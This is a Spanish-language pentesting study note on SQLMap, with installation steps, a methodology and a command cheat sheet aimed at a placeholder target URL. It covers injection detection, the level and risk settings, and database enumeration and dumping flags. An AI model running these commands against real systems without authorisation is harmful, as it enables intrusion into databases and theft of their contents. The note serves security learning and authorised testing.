---
tags:
  - sqlmap
  - webapp
---
## Conceptos Clave (TL;DR)

* **SQLMap** es una herramienta open-source que automatiza la detección y explotación de inyecciones SQL, soportando todas las técnicas (UNION, error-based, boolean/time-based blind, stacked, OOB) y multitud de motores.
* Viene preinstalada en distribuciones de pentest; también se obtiene clonando el repositorio oficial de GitHub.
* El uso más simple apunta a una URL con parámetro: SQLMap prueba automáticamente los vectores y confirma la inyección.
* Diferencia entre nivel de detección (`--level`, amplía dónde inyecta) e intensidad (`--risk`, amplía qué payloads usa).

## Herramientas Clave

* **sqlmap**: Motor de automatización de SQLi.
* **git / python3**: Para instalar/ejecutar desde fuente.

## Metodología Paso a Paso

### Fase 1: Instalación / disponibilidad
Verificar que `sqlmap` está disponible o clonarlo desde el repositorio oficial y ejecutarlo con Python.

### Fase 2: Primer escaneo
Apuntar a la URL con el parámetro objetivo y dejar que SQLMap detecte el DBMS y el tipo de inyección.

### Fase 3: Enumeración progresiva
Una vez confirmada la inyección, escalar con flags de enumeración (`--dbs`, `--tables`, `--dump`).

## Cheat Sheet de Comandos

```bash
# Instalación desde fuente
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
python3 sqlmap-dev/sqlmap.py --version

# Escaneo básico de una URL con parámetro GET
sqlmap -u "http://target/page.php?id=1" --batch

# Especificar parámetro a atacar
sqlmap -u "http://target/page.php?id=1" -p id

# Ajustar nivel (1-5) y riesgo (1-3)
sqlmap -u "http://target/page.php?id=1" --level=5 --risk=3

# Ver el banner, usuario actual y BD actual
sqlmap -u "http://target/page.php?id=1" --banner --current-user --current-db

# Forzar DBMS si ya se conoce (acelera)
sqlmap -u "http://target/page.php?id=1" --dbms=mysql
```

## "Gotchas" y Troubleshooting

* **--batch**: Responde automáticamente a los prompts con valores por defecto; imprescindible para no quedarse interactivo.
* **level vs risk**: Subir `--level` hace que pruebe cookies/cabeceras; subir `--risk` añade payloads potencialmente peligrosos (p.ej. basados en `OR`). Empezar bajo y escalar.
* **Sesión persistente**: SQLMap guarda los hallazgos en `~/.local/share/sqlmap/output/`; relanzar reutiliza la sesión y va más rápido. Usar `--flush-session` para empezar limpio.
